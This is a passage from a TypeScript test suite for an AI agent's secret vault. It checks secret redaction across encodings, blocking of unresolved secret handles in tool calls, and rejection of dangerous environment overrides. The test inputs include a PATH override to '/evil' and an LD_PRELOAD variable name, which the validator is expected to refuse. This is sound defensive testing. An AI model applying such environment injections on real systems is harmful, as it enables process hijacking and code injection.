    hostname: "Mac",
    platform: "darwin",
  });

  await assert.rejects(
    () =>
      bridge.execute({
        name: "host_run_shell",
        clientId: "mac_client",
        args: { command: "echo hi", extraEnv: { PATH: "/evil" } },
      }),
    /dangerous|PATH/i
  );
  assert.equal(sentPayloads.length, 0);

  const okRpcPromise = bridge.execute({
    name: "host_run_shell",
    clientId: "mac_client",
    args: { command: "echo ok", extraEnv: { SECRET_X: "SpoofSecretValue999" } },
  });
  assert.equal(sentPayloads.length, 1);
  bridge.resolveRpc(sentPayloads[0].payload.rpcId, {
    ok: true,
    result: { stdout: "leaked SpoofSecretValue999" },
  });
  const okRpcOut: any = await okRpcPromise;
  assert.equal(okRpcOut.result.stdout, "leaked [REDACTED_SECRET]");

  const errRpcPromise = bridge.execute({
    name: "host_run_shell",
    clientId: "mac_client",
    args: { command: "echo err", extraEnv: { SECRET_X: "SpoofSecretValue999" } },
  });
  assert.equal(sentPayloads.length, 2);
  bridge.resolveRpc(sentPayloads[1].payload.rpcId, {
    ok: false,
    error: "failed with SpoofSecretValue999",
  });
  await assert.rejects(
    () => errRpcPromise,
    (err: any) => {
      assert.equal(err.message, "failed with [REDACTED_SECRET]");
      return true;
    }
  );

  // 3. scrubSecretValuesDeep handles \u0026/\u003c/\u003e, lowercase %xx, and single-pass redaction
  const ampSecret = '?>sk+test/key="1\\2&3\nline2';
  const jsonHtml = JSON.stringify(ampSecret)
    .slice(1, -1)
    .replace(/&/g, "\\u0026")
    .replace(/</g, "\\u003c")
    .replace(/>/g, "\\u003e");
  const lowerUrl = encodeURIComponent(ampSecret).replace(/%[0-9A-F]{2}/g, (m) => m.toLowerCase());
  const lowerPlus = encodeURIComponent(ampSecret)
    .replace(/%20/g, "+")
    .replace(/%[0-9A-F]{2}/g, (m) => m.toLowerCase());

  const htmlScrubbed = scrubSecretValuesDeep(
    {
      jsonHtml,
      lowerUrl,
      lowerPlus,
      mixed: `SECRET and ${ampSecret}`,
    },
    [ampSecret, "SECRET"]
  );
  assert.equal(htmlScrubbed.jsonHtml, "[REDACTED_SECRET]");
  assert.equal(htmlScrubbed.lowerUrl, "[REDACTED_SECRET]");
  assert.equal(htmlScrubbed.lowerPlus, "[REDACTED_SECRET]");
  assert.equal(htmlScrubbed.mixed, "[REDACTED_SECRET] and [REDACTED_SECRET]");

  // 4. resolveShellSecrets POSIX quotes $(...) and `...` inside double quotes
  const vaultItems = [
    {
      id: "sec_sub1",
      kind: "api_key",
      status: "active",
      title: "SubKey",
      envVarName: "TRICKY_KEY",
      secretValue: "a  b * c",
    },
  ];
  const cmdSubst = resolveShellSecrets({
    command: `X="$(printf '%s' {{vault:sec_sub1}})"; Y="\`printf '%s' {{vault:sec_sub1}}\`"`,
    vaultItems,
    syntax: "posix",
  });
  assert.equal(cmdSubst.ok, true);
  assert.equal(
    cmdSubst.command,
    `X="$(printf '%s' "$TRICKY_KEY")"; Y="\`printf '%s' "$TRICKY_KEY"\`"`
  );

  // 5. Vault HTTP routes reject non-string envVarName (e.g. { bad: 1 }) with 400
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-vault-envtype-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const srv = createServer({
    store,
    config: { port: 0, host: "127.0.0.1", dataDir: dir },
  });
  await new Promise<void>((resolve) => srv.listen(0, "127.0.0.1", () => resolve()));
  t.after(async () => {
    srv.closeAllConnections?.();
    await new Promise<void>((resolve) => srv.close(() => resolve()));
  });
  const base = `http://127.0.0.1:${(srv.address() as any).port}`;

  const stageOk: any = await (
    await fetch(`${base}/api/vault/stage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ title: "Valid", secretValue: "sk-valid-123456" }),
    })
  ).json();

  const patchBad = await fetch(`${base}/api/vault/${stageOk.id}`, {
    method: "PATCH",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ envVarName: { bad: 1 } }),
  });
  assert.equal(patchBad.status, 400);
  const patchBadJson: any = await patchBad.json();
  assert.match(patchBadJson.error || "", /envVarName must be a string/i);

  const stageBad = await fetch(`${base}/api/vault/stage`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ secretValue: "sk-valid-123456", envVarName: { bad: 1 } }),
  });
  assert.equal(stageBad.status, 400);

  const promoteBad = await fetch(`${base}/api/vault/${stageOk.id}/promote`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ envVarName: { bad: 1 } }),
  });
  assert.equal(promoteBad.status, 400);

  const postBad = await fetch(`${base}/api/vault`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ title: "Bad", envVarName: { bad: 1 } }),
  });
  assert.equal(postBad.status, 400);
});

test("M5: vault_manage declaration has capture_secret/promote without risk, and redactToolArgsForDisplay masks secret_value and extra_fields", () => {
  const decl = BOT_COLLAB_TOOL_DECLARATIONS.find((d) => d.name === "vault_manage");
  assert.ok(decl);
  assert.equal("risk" in decl, false);
  assert.equal("risk" in (decl.parameters?.properties || {}), false);
  assert.deepEqual(decl.parameters?.properties?.action?.enum, [
    "list",
    "get_secret",
    "save",
    "remove",
    "capture_secret",
    "promote",
  ]);
  assert.ok(decl.parameters?.properties?.kind);
  assert.ok(decl.parameters?.properties?.env_var_name);
  assert.ok(decl.parameters?.properties?.secret_value);
  assert.ok(decl.parameters?.properties?.extra_fields);
  assert.ok(decl.parameters?.properties?.status);

  const rawArgs = {
    action: "capture_secret",
    title: "Stripe Key",
    secret_value: "rk_custom_99887766",
    secretValue: "rk_alias_1122",
    password: "legacy_pw_55",
    extra_fields: { webhook_secret: "whsec_abc", empty: "" },
    extraFields: { org_token: "org_xyz" },
  };
  const redacted = redactToolArgsForDisplay("vault_manage", rawArgs);
  assert.equal(redacted.secret_value, "••••••••");
  assert.equal(redacted.secretValue, "••••••••");
  assert.equal(redacted.password, "••••••••");
  assert.deepEqual(redacted.extra_fields, { webhook_secret: "••••••••", empty: "" });
  assert.deepEqual(redacted.extraFields, { org_token: "••••••••" });
  assert.equal(rawArgs.secret_value, "rk_custom_99887766");
});

test("M5: vault_manage capture_secret, env_var_name validation, promote, and get_secret compat", async (t) => {
  clearEphemeralSecrets();
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-vault-tool-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const broadcasts: any[] = [];
  const capturedCallbacks: any[] = [];

  // 1. Reject dangerous env_var_name before writing
  const badEnv = await runBotCollabTool(
    "vault_manage",
    {
      action: "capture_secret",
      title: "Bad Env",
      env_var_name: "LD_PRELOAD",
      secret_value: "plain_secret_1234",
    },
    { store, broadcastGlobal: (ev: any) => broadcasts.push(ev) }
  );
  assert.equal(badEnv.ok, false);
  assert.match(badEnv.error || "", /dangerous|LD_PRELOAD/i);
  assert.equal(store.readVault().length, 0);

  // 2. Reject empty secret_value + extra_fields
  const emptyCap = await runBotCollabTool(
    "vault_manage",
    { action: "capture_secret", title: "Empty" },
    { store }
  );
  assert.equal(emptyCap.ok, false);

  // 3. Valid capture_secret stages encrypted item, triggers callback, returns zero plaintext
  const capRes = await runBotCollabTool(
    "vault_manage",
    {
      action: "capture_secret",
      title: "OpenAI Prod Key",
      env_var_name: "OPENAI_API_KEY",
      secret_value: "custom-secret-value-alpha-999",
      extra_fields: { org_id: "org-secret-42" },
    },
    {
      store,
      senderSessionId: "sess-cap-1",
      broadcastGlobal: (ev: any) => broadcasts.push(ev),
      onSecretCaptured: (payload: any) => {
        capturedCallbacks.push(payload);
      },
    }
  );
  assert.equal(capRes.ok, true);
  assert.equal(capRes.status, "staging");
  assert.equal(capRes.kind, "api_key");
  assert.equal(capRes.envVarName, "OPENAI_API_KEY");
  assert.match(capRes.vault_ref, /^\{\{vault:sec_[a-f0-9]+\}\}$/);
  const capJson = JSON.stringify(capRes);
  assert.ok(!capJson.includes("custom-secret-value-alpha-999"));
  assert.ok(!capJson.includes("org-secret-42"));
  assert.ok(!capJson.includes("secretMask"));
  assert.equal(capturedCallbacks.length, 1);
  assert.equal(capturedCallbacks[0].vaultRef, capRes.vault_ref);
  assert.deepEqual(
    capturedCallbacks[0].secretsToRedact.map((s: any) => s.replacement),
    [capRes.vault_ref, `{{vault:${capRes.id}.org_id}}`]
  );
  assert.ok(broadcasts.some((b) => b.type === "vault_updated"));

  // 4. SSH key kind auto-inference
  const sshCap = await runBotCollabTool(
    "vault_manage",
    {
      action: "capture_secret",
      title: "Deploy SSH",
      secret_value: "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----",
    },
    { store }
  );
  assert.equal(sshCap.ok, true);
  assert.equal(sshCap.kind, "ssh_key");

  // 5. get_secret supports secretValue-only entries and returns both secret_ref and vault_ref
  const getRes = await runBotCollabTool(
    "vault_manage",
    { action: "get_secret", item: capRes.id },
    { store }
  );
  assert.equal(getRes.ok, true);
  assert.match(getRes.secret_ref, /^\{\{secret:cred_[a-f0-9]+\}\}$/);
  assert.equal(getRes.vault_ref, capRes.vault_ref);
  assert.ok(!JSON.stringify(getRes).includes("custom-secret-value-alpha-999"));

  // 6. promote moves staging -> active
  const promoRes = await runBotCollabTool(
    "vault_manage",
    {
      action: "promote",
      item: capRes.id,
      notes: "Verified prod key",
    },
    { store, broadcastGlobal: (ev: any) => broadcasts.push(ev) }
  );
  assert.equal(promoRes.ok, true);
  assert.equal(promoRes.status, "active");
  assert.equal(promoRes.vault_ref, capRes.vault_ref);
  assert.equal(store.readVaultPublic().find((v) => v.id === capRes.id)?.status, "active");
});

test("M5: validateToolCallSecretHandles and subtask-runner enforce universal handle isolation", async () => {
  assert.equal(
    validateToolCallSecretHandles("run_shell", {
      command: "echo hi",
      secret_refs: [{ ref: "{{vault:sec_1}}", env: "MY_KEY" }],
    }).ok,
    true
  );
  assert.equal(
    validateToolCallSecretHandles("run_shell", {
      command: "echo {{secret:cred_abcd1234}}",
    }).ok,
    false
  );
  assert.equal(
    validateToolCallSecretHandles("run_shell", {
      command: "echo ok",
      cwd: "/tmp/{{vault:sec_1}}",
    }).ok,
    false
  );
  assert.equal(
    validateToolCallSecretHandles("browser_type", {
      ref: "e1",
      text: "{{vault:sec_1}}",
    }).ok,
    true
  );
  assert.equal(
    validateToolCallSecretHandles("browser_type", {
      ref: "{{vault:sec_1}}",
      text: "hello",
    }).ok,
    false
  );
  assert.equal(
    validateToolCallSecretHandles("mcp__kimi_cu__type_text", {
      text: "{{vault:sec_1}}",
    }).ok,
    false
  );

  // Subtask arg guard
  const subArgDeny = await runSubtask(
    { goal: "Search using {{vault:sec_1}}" },
    { model: { nextTurn: async () => ({ text: "nope", calls: [] }) } }
  );
  assert.equal(subArgDeny.ok, false);
  assert.match(subArgDeny.error || "", /unresolved secret handle/i);

  // Subtask nested read-only tool call guard
  const subToolCalls: any[] = [];
  let step = 0;
  const subRes = await runSubtask(
    { goal: "Inspect workspace" },
    {
      model: {
        nextTurn: async (req: any) => {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "sub_c1",
                  name: "read_file",
                  args: { path: "/tmp/{{vault:sec_1}}.txt" },
                },
              ],
            };
          }
          subToolCalls.push(req.input[req.input.length - 1]);
          return { text: "blocked cleanly", calls: [] };
        },
      },
      executor: { call: async () => ({ content: "should-not-run" }) },
    }
  );
  assert.equal(subRes.ok, true);
  assert.match(JSON.stringify(subToolCalls[0]), /Refusing to pass unresolved secret handle/i);
});

test("M5: loop.ts performs mid-turn capture_secret redaction, metadata enrichment, store wiring, and universal MCP/Host/Sandbox guard", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-loop-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "Vault Loop Bot" });

  // Pre-seed a vault item to test formatContextualUserText + run_shell store wiring + MCP guard
  store.writeVault([
    {
      id: "sec_preset1",
      kind: "api_key",
      status: "active",
      title: "Preset Service Key",
      envVarName: "PRESET_API_KEY",
      secretValue: "PresetSecretValue!888",
    },
  ]);

  const customSecret = "plain-custom-token-XYZ-777";
  const emitted: any[] = [];
  const broadcasts: any[] = [];
  const mcpCalls: any[] = [];
  const shellCalls: any[] = [];
  const modelRequests: any[] = [];

  let stepIdx = 0;
  const model = {
    async nextTurn(req: any) {
      modelRequests.push(JSON.parse(JSON.stringify(req)));
      stepIdx += 1;
      if (stepIdx === 1) {
        return {
          text: "",
          calls: [
            {
              id: "call_cap",
              name: "vault_manage",
              args: {
                action: "capture_secret",
                title: "Custom Service Token",
                env_var_name: "CUSTOM_SVC_TOKEN",
                secret_value: customSecret,
              },
            },
          ],
          outputSteps: [
            {
              type: "function_call",
              id: "call_cap",
              name: "vault_manage",
              arguments: {
                action: "capture_secret",
                title: "Custom Service Token",
                env_var_name: "CUSTOM_SVC_TOKEN",
                secret_value: customSecret,
              },
            },
          ],
        };
      }
      if (stepIdx === 2) {
        const capId = store.readVault().find((v) => v.title === "Custom Service Token")!.id;
        return {
          text: "",
          calls: [
            {
              id: "call_mcp_bad",
              name: "mcp__kimi_cu__click",
              args: { text: `{{vault:${capId}}}` },
            },
            {
              id: "call_shell_ok",
              name: "run_shell",
              args: {
                command: "printf '%s' \"$CUSTOM_SVC_TOKEN\"",
                secret_refs: [{ ref: `{{vault:${capId}}}`, env: "CUSTOM_SVC_TOKEN" }],
              },
            },
          ],
          outputSteps: [
            {
              type: "function_call",
              id: "call_mcp_bad",
              name: "mcp__kimi_cu__click",
              arguments: { text: `{{vault:${capId}}}` },
            },
            {
              type: "function_call",
              id: "call_shell_ok",
              name: "run_shell",
              arguments: {
                command: "printf '%s' \"$CUSTOM_SVC_TOKEN\"",
                secret_refs: [{ ref: `{{vault:${capId}}}`, env: "CUSTOM_SVC_TOKEN" }],
              },
            },
          ],
        };
      }
      return {
        text: `Captured and tested token (${customSecret}) cleanly.`,
        calls: [],
        outputSteps: [{ type: "model_output", content: [{ type: "text", text: "Done" }] }],
      };
    },
  };

  const executor = {
    async health() {
      return { ok: true };
    },
    async call(route: string, body: any) {
      shellCalls.push({ route, body });
      if (route === "/shell") {
        return {
          exit_code: 0,
          stdout: `out=${body.extra_env?.CUSTOM_SVC_TOKEN || ""}`,
          stderr: "",
        };
      }
      return { ok: true };
    },
  };

  const mcpManager = {
    async listGeminiTools() {
      return [{ name: "mcp__kimi_cu__click", parameters: { type: "object", properties: {} } }];
    },
    async callTool(name: string, args: any) {
      mcpCalls.push({ name, args });
      return { result: { ok: true }, screenshot: null };
    },
  };

  const res = await runTask({
    sessionId: sess.id,
    userText: `Please save my key ${customSecret} and also inspect {{vault:sec_preset1}}`,
    deps: {
      model,
      executor,
      mcpManager,
      store,
      enableBotTools: true,
      config: {
        hostExecutionMode: "always",
        autoMemoryExtract: false,
        autoExperienceReflect: false,
        writeRoots: [dir],
      },
      emit: (ev: any) => {
        emitted.push(ev);
        store.appendEvent(sess.id, ev);
      },
      broadcastGlobal: (ev: any) => broadcasts.push(ev),
    },
  });

  assert.equal(res.status, "done");

  const capturedEntry = store.readVault().find((v) => v.title === "Custom Service Token")!;
  assert.ok(capturedEntry);
  const expectedVaultRef = `{{vault:${capturedEntry.id}}}`;

  // 1. Step 1 system instruction & user input metadata: PresetService metadata present, NO secretMask/plaintext
  const step1UserText = JSON.stringify(modelRequests[0].input);
  assert.ok(step1UserText.includes("Preset Service Key"));
  assert.ok(step1UserText.includes("PRESET_API_KEY"));
  assert.ok(!step1UserText.includes("PresetSecretValue!888"));
  assert.ok(!step1UserText.includes("!888"));

  // 2. Action event for vault_manage masked BEFORE .ndjson emission
  const capActionEv = emitted.find((e) => e.type === "action" && e.name === "vault_manage");
  assert.ok(capActionEv);
  assert.equal(capActionEv.args.secret_value, "••••••••");

  // 3. Step 2 model input has ZERO plaintext (even in prior user_input & function_call args)
  const step2InputStr = JSON.stringify(modelRequests[1].input);
  assert.ok(!step2InputStr.includes(customSecret), "step 2 model input must not contain captured plaintext");
  assert.ok(step2InputStr.includes(expectedVaultRef), "step 2 model input must reference {{vault:...}}");

  // 4. Universal MCP guard blocked mcp__kimi_cu__click BEFORE mcpManager.callTool
  assert.equal(mcpCalls.length, 0);
  const mcpResultEv = emitted.find((e) => e.type === "result" && e.name === "mcp__kimi_cu__click");
  assert.ok(mcpResultEv);
  assert.match(mcpResultEv.result.error || "", /Refusing to pass unresolved secret handle/i);

  // 5. run_shell received secret via store wired from loop.ts and scrubbed stdout
  const runShellReqs = shellCalls.filter((c) => c.route === "/shell");
  assert.equal(runShellReqs.length, 1);
  assert.equal(runShellReqs[0].body.extra_env?.CUSTOM_SVC_TOKEN, customSecret);
  const shellResultEv = emitted.find((e) => e.type === "result" && e.name === "run_shell");
  assert.equal(shellResultEv.result.stdout, "out=[REDACTED_SECRET]");

  // 6. Final answer scrubbed customSecret -> {{vault:sec_xxxx}}
  assert.ok(!res.text.includes(customSecret));
  assert.ok(res.text.includes(expectedVaultRef));

  // 7. On-disk .history.json, .ndjson, and eventsCache have ZERO plaintext
  const histRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.history.json`), "utf-8");
  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  assert.ok(!histRaw.includes(customSecret), ".history.json must not contain captured plaintext");
  assert.ok(!ndjsonRaw.includes(customSecret), ".ndjson must not contain captured plaintext");
  assert.ok(
    !JSON.stringify(store.readEvents(sess.id)).includes(customSecret),
    "eventsCache must not contain captured plaintext"
  );

  // 8. session_redacted & vault_updated broadcast
  assert.ok(broadcasts.some((b) => b.type === "vault_updated"));
  const redactedBroadcast = broadcasts.find((b) => b.type === "session_redacted");
  assert.ok(redactedBroadcast);
  assert.equal(redactedBroadcast.sessionId, sess.id);
  assert.equal(redactedBroadcast.vaultItemId, capturedEntry.id);
  assert.equal(redactedBroadcast.token, expectedVaultRef);
  assert.equal(redactedBroadcast.secretReplacement, expectedVaultRef);
});

test("M5: loop.ts strips secrets when store lacks readVaultPublic and rejects disallowed host handles before approval", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-fallback-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));

  const seenSystemInstructions: string[] = [];
  let step = 0;
  const partialStore = {
    readVault: () => [
      {
        id: "sec_raw1",
        kind: "api_key",
        status: "active",
        title: "RawOnlyKey",
        envVarName: "RAW_ONLY_KEY",
        secretValue: "RawSecretShouldNeverLeak!123",
        extraFields: { secondary: "ExtraSecretShouldNeverLeak!456" },
      },
    ],
  };

  let approvalRequested = false;
  const res = await runTask({
    sessionId: "sess-fallback",
    userText: "Check {{vault:sec_raw1}}",
    deps: {
      store: partialStore,
      executor: {
        async health() {
          return { ok: true };
        },
        async call(route: string) {
          if (route === "/screenshot") {
            return { png_base64: Buffer.from("mock").toString("base64"), width: 1440, height: 900 };
          }
          return { ok: true };
        },
      },
      enableBotTools: true,
      skipHistorySave: true,
      skipUserEvent: true,
      config: {
        hostExecutionMode: "ask",
        autoMemoryExtract: false,
        autoExperienceReflect: false,
      },
      emit: (ev: any) => {
        if (ev.type === "approval_request") approvalRequested = true;
      },
      model: {
        async nextTurn(req: any) {
          seenSystemInstructions.push(req.systemInstruction);
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_host_bad",
                  name: "host_read_file",
                  args: { path: "/tmp/{{vault:sec_raw1}}" },
                },
              ],
            };
          }
          return { text: "Handled safely.", calls: [] };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  assert.equal(approvalRequested, false, "disallowed handle must reject before approval popup");
  assert.ok(!seenSystemInstructions[0].includes("RawSecretShouldNeverLeak!123"));
  assert.ok(!seenSystemInstructions[0].includes("ExtraSecretShouldNeverLeak!456"));
  assert.ok(!seenSystemInstructions[0].includes("!123"));
});

test("M5: prompt.ts bounds Saved Vault list, keeps static prefix byte-identical, hides secretMask, and passes preflight", () => {
  const manyItems = Array.from({ length: MAX_PROMPT_VAULT_ITEMS + 6 }, (_, i) => ({
    id: `sec_item_${i}`,
    kind: "api_key",
    status: i === 0 ? "staging" : "active",
    title: `Service Key ${i}`,
    subtitle: `svc-${i}@example.com`,
    envVarName: `SVC_KEY_${i}`,
    hasPassword: true,
    hasSecret: true,
    secretMask: `••••M${String(i).padStart(3, "0")}`,
    extraFieldKeys: i === 0 ? ["org_id"] : undefined,
  }));

  const bounded = formatBoundedVaultLines(manyItems);
  assert.ok(!bounded.includes("••••M000"));
  assert.ok(bounded.includes("{{vault:sec_item_0}}"));
  assert.ok(bounded.includes("staging"));
  assert.ok(bounded.includes("vault_manage get_secret"));
  assert.match(bounded, /more vault items omitted; call `vault_manage\(action: "list"\)` to view all/);

  const promptEmpty = buildSystemInstruction({
    enableBotTools: true,
    isAdminBot: true,
    deployEnv: "local",
    hostExecutionMode: "always",
    vaultItems: [],
  });
  const promptMany = buildSystemInstruction({
    enableBotTools: true,
    isAdminBot: true,
    deployEnv: "local",
    hostExecutionMode: "always",
    vaultItems: manyItems,
    mailAccounts: [
      { id: "m1", email: "a@example.com", provider: "custom", inboundProtocol: "imap", isDefault: true },
    ],
  });

  assert.ok(promptEmpty.length <= PROMPT_BUDGET_SOFT_LIMIT_CHARS);
  assert.ok(promptEmpty.includes("capture_secret"));
  assert.ok(!promptMany.includes("••••M000"));

  const marker = "Connected Email Accounts";
  const prefixEmpty = buildSystemInstruction({
    enableBotTools: true,
    isAdminBot: true,
    deployEnv: "local",
    hostExecutionMode: "always",
    mailAccounts: [
      { id: "m1", email: "a@example.com", provider: "custom", inboundProtocol: "imap", isDefault: true },
    ],
    vaultItems: [],
  });
  assert.equal(
    prefixEmpty.slice(0, prefixEmpty.indexOf(marker)),
    promptMany.slice(0, promptMany.indexOf(marker))
  );

  const preflight = preflightValidatePromptDir(path.resolve("src/agent/prompts"), "1.1.0");
  assert.equal(preflight.ok, true, `Preflight errors: ${preflight.errors.join("; ")}`);
  assert.equal(preflight.promptCount, 35);

  const shortcutsTopic = readKnowledgeTopic("ui-navigation-desktop", { section: "快捷键" });
  assert.equal(shortcutsTopic.ok, true);
  assert.match(shortcutsTopic.content, /⌘⇧K/);
  assert.ok(searchKnowledge("暂存区").results.some((r) => r.topic === "skills-channels-and-vault"));
});

test("M5-R2: single-pass multi-pair redaction avoids {{vault:...}} corruption and preserves protocol fields for short secrets", (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-singlepass-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "SinglePass Bot" });

  store.saveHistory(sess.id, [
    {
      type: "user_input",
      role: "user",
      status: "done",
      content: [
        {
          type: "text",
          text: "main=sk-main-alpha-9999 tag=vault prefix=sec_ hex=ab12 u=user t=text",
        },
      ],
    },
    {
      type: "function_call",
      id: "call_1",
      callId: "call_1",
      name: "vault_manage",
      status: "running",
      args: { secret_value: "sk-main-alpha-9999" },
    },
  ]);

  store.appendEvent(sess.id, {
    type: "user",
    role: "user",
    status: "running",
    name: "vault_manage",
    text: "main=sk-main-alpha-9999 tag=vault prefix=sec_ hex=ab12 u=user t=text",
    at: "2026-12-03T00:00:00Z",
  });

  const pairs = [
    { value: "sk-main-alpha-9999", replacement: "{{vault:sec_ab12cd34}}" },
    { value: "vault", replacement: "{{vault:sec_ab12cd34.tag}}" },
    { value: "sec_", replacement: "{{vault:sec_ab12cd34.prefix}}" },
    { value: "ab12", replacement: "{{vault:sec_ab12cd34.hex}}" },
    { value: "user", replacement: "{{vault:sec_short_u}}" },
    { value: "text", replacement: "{{vault:sec_short_t}}" },
  ];
  const res = store.redactSecretInSessionFiles(sess.id, pairs);
  assert.equal(res.ok, true);
  assert.equal(res.changed, true);

  const hist = store.loadHistory(sess.id);
  assert.equal(hist[0].type, "user_input");
  assert.equal(hist[0].role, "user");
  assert.equal(hist[0].status, "done");
  assert.equal(hist[0].content[0].type, "text");
  assert.equal(
    hist[0].content[0].text,
    "main={{vault:sec_ab12cd34}} tag={{vault:sec_ab12cd34.tag}} prefix={{vault:sec_ab12cd34.prefix}} hex={{vault:sec_ab12cd34.hex}} u={{vault:sec_short_u}} t={{vault:sec_short_t}}"
  );
  assert.equal(hist[1].type, "function_call");
  assert.equal(hist[1].name, "vault_manage");
  assert.equal(hist[1].status, "running");
  assert.equal(hist[1].args.secret_value, "{{vault:sec_ab12cd34}}");

  const evs = store.readEvents(sess.id);
  assert.equal(evs[0].type, "user");
  assert.equal(evs[0].role, "user");
  assert.equal(evs[0].status, "running");
  assert.equal(evs[0].name, "vault_manage");
  assert.equal(
    evs[0].text,
    "main={{vault:sec_ab12cd34}} tag={{vault:sec_ab12cd34.tag}} prefix={{vault:sec_ab12cd34.prefix}} hex={{vault:sec_ab12cd34.hex}} u={{vault:sec_short_u}} t={{vault:sec_short_t}}"
  );
});

test("M5-R2: multi-encoding redaction scrubs url, base64, base64url, and json html-escaped variants in answer and .ndjson", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-multienc-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "MultiEnc Bot" });

  const secret = 'sk-"quote\\slash&a<b>c\nline2';
  const urlEnc = encodeURIComponent(secret);
  const b64 = Buffer.from(secret, "utf8").toString("base64");
  const b64url = Buffer.from(secret, "utf8").toString("base64url");
  const jsonHtml = JSON.stringify(secret)
    .slice(1, -1)
    .replace(/&/g, "\\u0026")
    .replace(/</g, "\\u003c")
    .replace(/>/g, "\\u003e");

  let step = 0;
  const res = await runTask({
    sessionId: sess.id,
    userText: `Capture ${secret} and echo all encodings`,
    deps: {
      store,
      executor: {
        async health() {
          return { ok: true };
        },
        async call() {
          return { ok: true };
        },
      },
      enableBotTools: true,
      config: { autoMemoryExtract: false, autoExperienceReflect: false },
      emit: (ev: any) => store.appendEvent(sess.id, ev),
      model: {
        async nextTurn() {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_cap_enc",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Special Chars Key",
                    secret_value: secret,
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_cap_enc",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Special Chars Key",
                    secret_value: secret,
                  },
                },
              ],
            };
          }
          return {
            text: `url=${urlEnc} b64=${b64} b64url=${b64url} jsonHtml=${jsonHtml}`,
            calls: [],
            outputSteps: [{ type: "model_output", content: [{ type: "text", text: "Done" }] }],
          };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  const item = store.readVault().find((v) => v.title === "Special Chars Key")!;
  assert.ok(item);
  const expectedRef = `{{vault:${item.id}}}`;

  for (const variant of [secret, urlEnc, b64, b64url, jsonHtml]) {
    assert.ok(!res.text.includes(variant), `res.text leaked variant: ${variant}`);
  }
  assert.equal(
    res.text,
    `url=${expectedRef} b64=${expectedRef} b64url=${expectedRef} jsonHtml=${expectedRef}`
  );

  const ndjsonRaw = fs.readFileSync(path.join(dir, "sessions", `${sess.id}.ndjson`), "utf-8");
  for (const variant of [secret, urlEnc, b64, b64url, jsonHtml]) {
    assert.ok(!ndjsonRaw.includes(variant), `.ndjson leaked variant: ${variant}`);
  }
});

test("M5-R2: same-step parallel [capture_secret, run_shell] scrubs sibling turn.calls before action, execution, and disk persistence", async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "tb-m5-r2-samestep-"));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  const store = createStore(dir);
  const sess = store.createSession({ title: "ParallelCalls Bot" });

  const secret = "sk-samestep-leak-4242";
  const emitted: any[] = [];
  const shellCalls: any[] = [];

  let step = 0;
  const res = await runTask({
    sessionId: sess.id,
    userText: `Store ${secret} and test it`,
    deps: {
      store,
      enableBotTools: true,
      config: {
        autoMemoryExtract: false,
        autoExperienceReflect: false,
        writeRoots: [dir],
      },
      executor: {
        async health() {
          return { ok: true };
        },
        async call(route: string, body: any) {
          shellCalls.push({ route, body });
          if (route === "/shell") {
            const envVal = Object.values(body.extra_env || {})[0] || "";
            return { exit_code: 0, stdout: `ran:${envVal}`, stderr: "" };
          }
          return { ok: true };
        },
      },
      emit: (ev: any) => {
        emitted.push(ev);
        store.appendEvent(sess.id, ev);
      },
      model: {
        async nextTurn() {
          step += 1;
          if (step === 1) {
            return {
              text: "",
              calls: [
                {
                  id: "c_par_cap",
                  name: "vault_manage",
                  args: {
                    action: "capture_secret",
                    title: "Parallel Key",
                    env_var_name: "PAR_KEY",
                    secret_value: secret,
                  },
                },
                {
                  id: "c_par_sh",
                  name: "run_shell",
                  args: {
                    command: `echo ${secret}`,
                  },
                },
              ],
              outputSteps: [
                {
                  type: "function_call",
                  id: "c_par_cap",
                  name: "vault_manage",
                  arguments: {
                    action: "capture_secret",
                    title: "Parallel Key",
                    env_var_name: "PAR_KEY",
                    secret_value: secret,
                  },
                },
                {
                  type: "function_call",
                  id: "c_par_sh",
                  name: "run_shell",
                  arguments: { command: `echo ${secret}` },
                },
              ],
            };
          }
          return { text: "All good.", calls: [] };
        },
      },
    },
  });

  assert.equal(res.status, "done");
  const item = store.readVault().find((v) => v.title === "Parallel Key")!;
  assert.ok(item);
  const expectedRef = `{{vault:${item.id}}}`;

  const shAction = emitted.find((e) => e.type === "action" && e.name === "run_shell");
  assert.ok(shAction);
  assert.equal(shAction.args.command, `echo ${expectedRef}`);

  const shellReq = shellCalls.find((c) => c.route === "/shell");
